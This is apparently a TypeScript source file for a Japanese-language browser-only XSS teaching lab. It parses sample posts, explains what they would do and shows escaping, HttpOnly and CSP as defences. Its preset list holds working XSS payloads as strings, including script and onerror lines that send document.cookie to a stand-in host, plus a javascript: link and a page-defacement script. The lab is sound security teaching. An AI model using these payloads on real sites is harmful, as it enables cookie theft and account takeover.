/*
 * =====================================================================
 *  XSS体験ラボ（すべてブラウザ内のシミュレーション）
 * =====================================================================
 *
 * ■ XSS（クロスサイトスクリプティング）とは
 *   掲示板などが、利用者の書き込みを「ただの文字」ではなく「HTML」として表示してしまうと、
 *   書き込みに混ぜた <script> などが、それを読んだ別の人のブラウザで実行される。
 *   書き込みがサーバに保存され、読んだ人全員が被害に遭うものを「蓄積型XSS」と呼ぶ。
 *
 * ■ このラボの安全設計（いちばん大事なところ）
 *   投稿された文字列は、ページの中に一度も HTML として差し込まない（innerHTML を使わない）。
 *   代わりに DOMParser で「ブラウザならこう解釈する」という構造だけを取り出し、
 *   ・表示用には、安全な部品（太字など）だけを組み立て直して見せる
 *   ・危険な部品（script や onerror など）は、赤い印（page.tsx の Danger）に置き換えて見せる
 *   ・それが実行されたら何が起きるかは、コードの中身を読んで「説明」するだけ
 *   DOMParser で作った文書の中のスクリプトは実行されない（仕様でそう決まっている）。
 *   さらにこのサイトは CSP で、ページに埋め込まれたスクリプトを一切動かさない設定になっている。
 *
 * ■ 3つの防御の役割
 *   エスケープ : 書き込みをHTMLとして解釈させない。根本対策（穴そのものをふさぐ）
 *   HttpOnly   : スクリプトが動いても document.cookie でログインCookieを読ませない（被害を減らす）
 *   CSP        : ページに埋め込まれたスクリプトの実行をブラウザが拒否する（保険）
 * =====================================================================
 */
// さとうさんのログインCookie（架空）。HttpOnly が無いと JavaScript から読めてしまう
const VICTIM_COOKIE = "session=7f3a91c0d2";

// ---- お手本の書き込み（文字列として持っているだけで、どこでも実行しない） ----
export const PRESETS: [label: string, text: string][] = [
  ["普通の書き込み", "はじめまして！よろしくお願いします。"],
  ["太字だけ（無害なHTML）", "<b>重要</b>なお知らせです"],
  ["scriptタグ", '<script>new Image().src="https://collect.example/?c="+document.cookie</script>'],
  ["画像のエラー", "<img src=\"x\" onerror=\"new Image().src='https://collect.example/?c='+document.cookie\">"],
  ["javascript:リンク", '<a href="javascript:alert(document.cookie)">プレゼントはこちら</a>'],
  ["画面の書き換え", '<script>document.body.innerHTML="<h1>このサイトは閉鎖しました</h1>"</script>']
];

/* -------------------------------------------------------------------
 * 下ごしらえ：on〜 属性の名前を data-xss-on〜 に変えてから解析する
 *   DOMParser で作った文書の中のコードは実行されない（確認済み）。
 *   ただし Chrome は、CSP のあるページで on〜 属性を解析しただけで
 *   「インラインのイベントハンドラは禁止」という違反報告をコンソールに出す。
 *   実害はないが紛らわしいので、名前を変えて「ただのデータ属性」として読む。
 * ------------------------------------------------------------------- */
const ON = "data-xss-";
export const defang = (raw: string) => raw.replace(/([\s/"'])(on[a-z]+)(\s*=)/gi, `$1${ON}$2$3`);
export const isOn = (name: string) => name.toLowerCase().startsWith(ON + "on");
const onName = (name: string) => name.slice(ON.length);

/* -------------------------------------------------------------------
 * 解析①：書き込みの中で「実行されるコード」を探す
 *
 * ブラウザは HTML の中の次のものを JavaScript として実行する：
 *   - <script> タグの中身                     → 表示された瞬間に実行
 *   - onerror / onload などの「on〜」属性     → そのイベントが起きたときに実行
 *       （<img src="x" onerror=…> は画像の読み込みが失敗した瞬間＝すぐ実行）
 *   - href="javascript:…" のリンク            → クリックされたときに実行
 * ------------------------------------------------------------------- */
export type Executable = { how: string; when: string; code: string };

export function findExecutable(raw: string): Executable[] {
  const doc = new DOMParser().parseFromString(defang(raw), "text/html");   // ← 実行はされない
  const found: Executable[] = [];
  for (const s of doc.querySelectorAll("script")) {
    found.push({ how: "<script> タグ", when: "表示した瞬間", code: s.textContent ?? "" });
  }
  for (const el of doc.body.querySelectorAll("*")) {
    for (const a of el.attributes) {
      if (isOn(a.name)) {
        const ev = onName(a.name);
        const auto = /^on(error|load)$/i.test(ev);
        found.push({ how: `<${el.localName} ${ev}=…>`, when: auto ? "表示した瞬間" : `${ev.slice(2)} のとき（操作が必要）`, code: a.value });
      }
      if ((a.name === "href" || a.name === "src") && /^\s*javascript:/i.test(a.value)) {
        found.push({ how: `${a.name}="javascript:…"`, when: "クリックしたとき（操作が必要）", code: a.value.replace(/^\s*javascript:/i, "") });
      }
    }
  }
  return found;
}

/* -------------------------------------------------------------------
 * 解析③：実行されたら何が起きるか（コードの中身を読んで説明するだけ）
 * ------------------------------------------------------------------- */
export type Effect = { bad: boolean; text: string; stolen?: string };

export function effectOf(code: string, httpOnly: boolean): Effect {
  if (/document\.cookie/.test(code)) {
    if (httpOnly) return { bad: false, text: "document.cookie を読もうとしたが、ログインCookieは HttpOnly なので空だった。盗めたものは何もない。", stolen: "（空っぽ：HttpOnly のCookieはJavaScriptから読めない）" };
    return { bad: true, text: `ログインCookie「${VICTIM_COOKIE}」が攻撃者のサーバへ送られた。攻撃者はこれを使って、さとうさんになりすましてログインできる。`, stolen: VICTIM_COOKIE };
  }
  if (/innerHTML|location|document\.write/.test(code)) return { bad: true, text: "ページの中身が書き換えられた（偽のお知らせや、偽のログイン画面を出すこともできる）。HttpOnly ではこれは防げない。" };
  return { bad: true, text: "攻撃者の好きなコードが、さとうさんの権限で実行された。" };
}

/* サーバが出力するHTML。エスケープすると、タグの記号が「ただの文字」の書き方に置き換わる */
export function serverHtml(raw: string, escaped: boolean): string {
  const out = escaped ? raw.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/"/g, "&quot;") : raw;
  return `<div class="post">${out}</div>`;
}
